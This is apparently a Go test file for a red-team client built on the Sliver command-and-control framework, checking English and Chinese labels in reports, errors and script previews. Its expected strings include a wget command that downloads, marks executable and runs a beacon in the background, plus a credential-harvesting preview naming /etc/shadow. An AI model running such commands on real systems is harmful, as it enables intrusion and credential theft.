package app

import (
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/bishopfox/sliver/protobuf/sliverpb"
)

func TestAppLanguageAndDialogLabels(t *testing.T) {
	app := &App{}
	if got := app.currentLanguage(); got != "en" {
		t.Fatalf("zero-value language = %q, want en", got)
	}
	if err := app.SetLanguage("zh-CN"); err != nil {
		t.Fatal(err)
	}
	for en, zh := range dialogTranslations {
		if got := app.dialogText(en); got != zh {
			t.Errorf("dialogText(%q) = %q, want %q", en, got, zh)
		}
	}
	if got := app.dialogText("Select replacement for /index.html"); got != "选择用于替换 /index.html 的文件" {
		t.Errorf("dynamic replacement dialogText() = %q, want Chinese title with exact path", got)
	}
	if err := app.SetLanguage("fr"); err == nil {
		t.Fatal("SetLanguage accepted an unsupported language")
	}
	if got := app.currentLanguage(); got != "zh-CN" {
		t.Fatalf("invalid language changed state to %q", got)
	}
	if err := app.SetLanguage("en"); err != nil {
		t.Fatal(err)
	}
	for en := range dialogTranslations {
		if got := app.dialogText(en); got != en {
			t.Errorf("English dialogText(%q) = %q", en, got)
		}
	}
	if got := app.dialogText("Select replacement for /index.html"); got != "Select replacement for /index.html" {
		t.Errorf("English dynamic replacement dialogText() = %q", got)
	}
}

func TestConfigStoreErrorsFollowLanguage(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	app := &App{}
	outside := filepath.Join(home, "outside.cfg")
	if err := os.WriteFile(outside, []byte("not json"), 0o600); err != nil {
		t.Fatal(err)
	}

	for _, tc := range []struct {
		lang       string
		wantConfig string
		wantRemove string
	}{
		{lang: "en", wantConfig: "invalid operator config: parse config:", wantRemove: "refusing to remove a config outside the known stores"},
		{lang: "zh-CN", wantConfig: "操作员配置无效: 解析配置失败：", wantRemove: "拒绝删除已知配置目录之外的配置"},
	} {
		t.Run(tc.lang, func(t *testing.T) {
			if err := app.SetLanguage(tc.lang); err != nil {
				t.Fatal(err)
			}
			_, err := app.ImportConfig(outside)
			if err == nil || !strings.Contains(err.Error(), tc.wantConfig) {
				t.Fatalf("ImportConfig error = %v, want prefix/detail %q", err, tc.wantConfig)
			}
			if errors.Unwrap(err) == nil {
				t.Fatal("ImportConfig no longer wraps the config parser error")
			}
			if tc.lang == "zh-CN" && strings.Contains(err.Error(), "invalid operator config") {
				t.Fatalf("application prefix was not localized: %v", err)
			}
			if err := app.RemoveSavedConfig(outside); err == nil || err.Error() != tc.wantRemove {
				t.Fatalf("RemoveSavedConfig error = %v, want %q", err, tc.wantRemove)
			}
		})
	}

	if err := app.SetLanguage("zh-CN"); err != nil {
		t.Fatal(err)
	}
	if err := app.RemoveSavedConfig(filepath.Join(home, "notes.txt")); err == nil || err.Error() != "拒绝删除非配置文件" {
		t.Fatalf("non-config error = %v", err)
	}
}

func preserveReportState(t *testing.T) {
	t.Helper()
	stateMu.Lock()
	oldChain, oldIOCs, oldCounter, oldStart := killChain, iocList, iocCounter, engagementStart
	stateMu.Unlock()
	t.Cleanup(func() {
		stateMu.Lock()
		killChain, iocList, iocCounter, engagementStart = oldChain, oldIOCs, oldCounter, oldStart
		stateMu.Unlock()
	})
}

func TestGenerateReportLabelsAndRawData(t *testing.T) {
	preserveReportState(t)
	home := t.TempDir()
	t.Setenv("HOME", home)
	stateMu.Lock()
	killChain = KillChainState{Access: true}
	iocList = []IOCEntry{{ID: 1, Timestamp: "12:34:56", Host: "RawHost", Type: "file", Path: `C:\Windows\Temp\implant.exe`, Detail: "Keep This Detail"}}
	iocCounter = 1
	engagementStart = nil
	stateMu.Unlock()

	if err := os.MkdirAll(configDir(), 0o700); err != nil {
		t.Fatal(err)
	}
	entry := auditEntry{Time: "2026-01-02T03:04:05Z", Action: "raw-action", Target: "RawTarget", Detail: "Keep Audit Detail"}
	data, err := json.Marshal(entry)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(configDir(), "audit.log"), append(data, '\n'), 0o600); err != nil {
		t.Fatal(err)
	}

	app := &App{}
	if err := app.SetLanguage("zh-CN"); err != nil {
		t.Fatal(err)
	}
	report := app.GenerateReport()
	for _, want := range []string{
		"# 行动报告", "**持续时间：**", "**生成时间：**", "## 攻击链进度",
		"| 阶段 | 状态 |", "| 初始访问 | [完成] |", "| 侦察 | [未完成] |",
		"## 失陷指标", "| 时间 | 主机 | 类型 | 路径 | 详情 |",
		"## 操作员操作（最近 50 条）", "| 时间 | 操作 | 目标 | 详情 |", "## 清理脚本",
		"12:34:56 | RawHost | file | `C:\\Windows\\Temp\\implant.exe` | Keep This Detail",
		"2026-01-02T03:04:05Z | raw-action | RawTarget | Keep Audit Detail",
		`del /f "C:\Windows\Temp\implant.exe"`, `rm -f "C:\Windows\Temp\implant.exe"`,
	} {
		if !strings.Contains(report, want) {
			t.Errorf("Chinese report missing %q\n%s", want, report)
		}
	}
	for _, unwanted := range []string{"# Engagement Report", "## Kill Chain Progress", "No IOCs tracked.", "No audit entries."} {
		if strings.Contains(report, unwanted) {
			t.Errorf("Chinese report contains untranslated label %q", unwanted)
		}
	}

	if err := app.SetLanguage("en"); err != nil {
		t.Fatal(err)
	}
	report = app.GenerateReport()
	for _, want := range []string{"# Engagement Report", "**Duration:**", "## Kill Chain Progress", "| Initial Access | [DONE] |", "## Indicators of Compromise", "## Operator Actions (Last 50)", "## Cleanup Script", "RawHost", "Keep Audit Detail"} {
		if !strings.Contains(report, want) {
			t.Errorf("English report missing %q", want)
		}
	}
}

func TestGenerateReportEmptyStatesAndLanguageSnapshot(t *testing.T) {
	preserveReportState(t)
	t.Setenv("HOME", t.TempDir())
	stateMu.Lock()
	killChain = KillChainState{}
	iocList = nil
	iocCounter = 0
	engagementStart = nil
	stateMu.Unlock()
	app := &App{}
	if err := app.SetLanguage("zh-CN"); err != nil {
		t.Fatal(err)
	}
	report := app.GenerateReport()
	for _, want := range []string{"暂无 IOC 记录。", "暂无审计记录。", "# No IOCs tracked"} {
		if !strings.Contains(report, want) {
			t.Errorf("empty Chinese report missing %q", want)
		}
	}

	done := make(chan struct{})
	go func() {
		defer close(done)
		for range 40 {
			_ = app.SetLanguage("en")
			_ = app.SetLanguage("zh-CN")
		}
	}()
	for range 20 {
		report = app.GenerateReport()
		chinese := strings.Contains(report, "# 行动报告")
		english := strings.Contains(report, "# Engagement Report")
		if chinese == english {
			t.Fatalf("report has mixed or missing title language: chinese=%v english=%v", chinese, english)
		}
		if chinese && (strings.Contains(report, "## Kill Chain Progress") || strings.Contains(report, "## Operator Actions (Last 50)")) {
			t.Fatal("Chinese report contains English section labels")
		}
		if english && (strings.Contains(report, "## 攻击链进度") || strings.Contains(report, "## 操作员操作（最近 50 条）")) {
			t.Fatal("English report contains Chinese section labels")
		}
	}
	<-done
}

func TestConnectionErrorLocalization(t *testing.T) {
	for _, tc := range []struct {
		input string
		want  string
	}{
		{"read config: open /tmp/a: b: permission denied", "读取配置失败：open /tmp/a: b: permission denied"},
		{"parse config: invalid character 'D'", "解析配置失败：invalid character 'D'"},
		{"load client cert/key: tls: raw detail", "加载客户端证书/密钥失败：tls: raw detail"},
		{"failed to parse teamserver CA certificate", "解析 teamserver CA 证书失败"},
		{"no server certificate received", "未收到服务器证书"},
		{"dial 127.0.0.1:443: server cert verification failed: x509: Delete", "连接 127.0.0.1:443 失败：服务器证书验证失败：x509: Delete"},
		{"dial raw-host:444: parse server cert: x509: Delete", "连接 raw-host:444 失败：解析服务器证书失败：x509: Delete"},
		{"dial raw-host:444: context deadline exceeded", "连接 raw-host:444 失败：context deadline exceeded"},
		{"remote RPC says Delete", "remote RPC says Delete"},
	} {
		if got := localizeConnectionMessage("zh-CN", tc.input); got != tc.want {
			t.Errorf("localizeConnectionMessage(%q) = %q, want %q", tc.input, got, tc.want)
		}
		if got := localizeConnectionMessage("en", tc.input); got != tc.input {
			t.Errorf("English connection error changed: %q", got)
		}
	}
	cause := errors.New("parse server cert: raw certificate")
	localized := localizeConnectionError("zh-CN", cause)
	if !errors.Is(localized, cause) {
		t.Fatal("localized connection error lost its wrapped cause")
	}

	path := filepath.Join(t.TempDir(), "bad.cfg")
	if err := os.WriteFile(path, []byte("not json"), 0o600); err != nil {
		t.Fatal(err)
	}
	app := &App{}
	if err := app.SetLanguage("zh-CN"); err != nil {
		t.Fatal(err)
	}
	result := app.Connect(path)
	if !strings.HasPrefix(result.Error, "解析配置失败：") || strings.Contains(result.Error, "parse config") {
		t.Fatalf("Connect returned an unlocalized config error: %q", result.Error)
	}
}

func TestServiceViewLabelsAndRawFields(t *testing.T) {
	details := &sliverpb.ServiceDetails{
		Name: "RawService", DisplayName: "Delete", Description: "Running raw description",
		Status: 4, StartupType: 2, BinPath: `C:\Raw Path\svc.exe`, Account: "LocalSystem",
	}
	view := serviceView(details, "zh-CN")
	if view.Status != "正在运行" || view.StartupType != "自动" {
		t.Fatalf("localized service labels = %q/%q", view.Status, view.StartupType)
	}
	if view.Name != details.Name || view.DisplayName != details.DisplayName || view.Description != details.Description || view.BinPath != details.BinPath || view.Account != details.Account {
		t.Fatalf("service raw fields changed: %+v", view)
	}
	for code, want := range map[uint32]string{1: "已停止", 2: "正在启动", 3: "正在停止", 4: "正在运行", 5: "正在继续", 6: "正在暂停", 7: "已暂停", 99: "未知(99)"} {
		if got := serviceStatusLabel(code, "zh-CN"); got != want {
			t.Errorf("serviceStatusLabel(%d) = %q, want %q", code, got, want)
		}
	}
	for code, want := range map[uint32]string{0: "引导", 1: "系统", 2: "自动", 3: "手动", 4: "已禁用"} {
		if got := serviceStartupLabel(code, "zh-CN"); got != want {
			t.Errorf("serviceStartupLabel(%d) = %q, want %q", code, got, want)
		}
	}
	if got := serviceView(details, "en"); got.Status != "Running" || got.StartupType != "Automatic" {
		t.Fatalf("English service labels = %q/%q", got.Status, got.StartupType)
	}
}

func TestScriptPreviewLocalizationAndRawCommands(t *testing.T) {
	app := &App{}
	if err := app.SetLanguage("zh-CN"); err != nil {
		t.Fatal(err)
	}
	result := app.ScriptPreview("abcdef123456", "ScriptSpawnLocal", map[string]string{"targetOS": "windows", "arch": "amd64", "profileName": "Delete"})
	for _, want := range []string{
		"=== 预览 / 试运行：ScriptSpawnLocal ===", "[Pivot 会话]：abcdef12",
		"步骤 1：检查与配置匹配的活动监听器 'Delete'",
		"步骤 2：生成信标植入体（OS: windows, Arch: amd64, 配置：Delete)",
		`C:\Windows\Temp\spawn_123456.exe`, "步骤 6：轮询会话/信标",
	} {
		if !strings.Contains(result.Output, want) {
			t.Errorf("localized spawn preview missing %q\n%s", want, result.Output)
		}
	}

	ssh := app.ScriptPreview("session", "ScriptSSHDeploy", map[string]string{"targetHost": "Delete", "user": "raw-user", "beaconPath": "/tmp/a: b"})
	rawCommand := "  wget -q http://<pivot_lan_ip>:<random_port>/<beacon_file> -O /tmp/.deploy_YYYYY && chmod +x /tmp/.deploy_YYYYY && /tmp/.deploy_YYYYY &"
	for _, want := range []string{"步骤 1：读取本地信标文件：/tmp/a: b", "raw-user@Delete:22", rawCommand} {
		if !strings.Contains(ssh.Output, want) {
			t.Errorf("localized SSH preview missing %q\n%s", want, ssh.Output)
		}
	}
	loot := app.ScriptPreview("session", "ScriptHarvestCreds", nil)
	if !strings.Contains(loot.Output, "[已启用战利品路由]") || !strings.Contains(loot.Output, "/etc/shadow") {
		t.Fatalf("localized loot preview is incomplete: %s", loot.Output)
	}
	unknown := app.ScriptPreview("session", "Delete", nil)
	if unknown.Error != "未知脚本：Delete" {
		t.Fatalf("unknown script error = %q", unknown.Error)
	}

	if err := app.SetLanguage("en"); err != nil {
		t.Fatal(err)
	}
	english := app.ScriptPreview("session", "ScriptSpawnLocal", map[string]string{"profileName": "Delete"})
	if !strings.Contains(english.Output, "=== PREVIEW / DRY-RUN: ScriptSpawnLocal ===") || !strings.Contains(english.Output, "Step 1:") {
		t.Fatalf("English preview did not restore source labels: %s", english.Output)
	}
}

func TestScriptMissingProfileErrorFollowsLanguage(t *testing.T) {
	t.Setenv("HOME", t.TempDir())
	app := &App{audit: newAuditLogger()}
	if err := app.SetLanguage("zh-CN"); err != nil {
		t.Fatal(err)
	}
	result := app.ScriptGetSystem("", "")
	if result.Error != "请提供配置名称（已保存的植入体配置）" {
		t.Fatalf("ScriptGetSystem missing-profile error = %q", result.Error)
	}
}
